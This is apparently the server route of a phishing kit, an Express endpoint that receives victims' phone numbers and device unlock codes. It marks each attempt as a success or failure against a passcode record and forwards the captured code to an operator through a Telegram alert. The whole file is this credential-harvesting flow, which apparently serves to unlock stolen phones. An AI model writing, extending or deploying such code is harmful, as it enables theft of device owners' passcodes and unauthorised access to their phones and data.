import 'dotenv/config';
import express from 'express';
import obtainedPasscodeModel from '../../models/obtainedPasscodeModel.js';
import passcodesModel from '../../models/passcodesModel.js'; // Usado para el filtro
import notifications from '../../helpers/notifications.js';

const router = express.Router();

router.post('/addCode', async (req, res) => {
    try {
        const {
            username,
            method,
            status, // 1: Correcto, 2: Fallido, 3: Opción menú
            details,
            codeUnlock,
            ip,
            userAgent,
            phone
        } = req.body;

        // Validaciones básicas
        if (!username || !codeUnlock || !phone) {
            return res.status(400).json({
                status: false,
                message: "Missing required fields: username, phone or codeUnlock"
            });
        }

       

        // 1. Lógica de actualización en passcodesModel según el status
        if (status === 1 || status === 2) {
            const isSuccess = (status === 1);
            
            await passcodesModel.findOneAndUpdate(
                { phone: phone }, // Filtramos por el teléfono
                { status: isSuccess }, // true si es "1", false si es "2"
                { new: true }
            );
            console.log(`Update: Phone ${phone} status set to ${isSuccess}`);
        }

        // 2. Crear instancia para el historial (obtainedPasscodeModel)
        const newCode = new obtainedPasscodeModel({
            username,
            method,
            status,
            details,
            codeUnlock,
            phone
        });

        // 3. Guardar en la DB de registros y enviar notificación (Solo si no es opción de menú "3")
        if (status !== "3") {
            const savedData = await newCode.save();
            if (savedData) {
                try {
                    await notifications.sendTelegramPasscode(
                        `<b>🚨 Datos recibidos (${status === 1 ? 'EXITO' : 'ERROR'})</b>`
                        + `\n━━━━━━━━━━━━━━━━━━`
                        + `\n<b>📱 Teléfono:</b> ${phone}`
                        + `\n<b>🖥 Código:</b> <code>${codeUnlock}</code>`
                        + `\n<b>📝 Detalle:</b> ${details}`
                        + `\n━━━━━━━━━━━━━━━━━━`,
                        username,
                        ip,
                        userAgent,
                        req
                    );
                } catch (teleError) {
                    console.error('Telegram failed but continuing:', teleError.message);
                }
            }
        }

        return res.status(200).json({
            status: true,
            message: "Process completed successfully",
        });

    } catch (error) {
        console.error("❌ Error in addCode route:", error);
        return res.status(500).json({
            status: false,
            message: "Internal server error",
            error: error.message
        });
    }
});

export default router;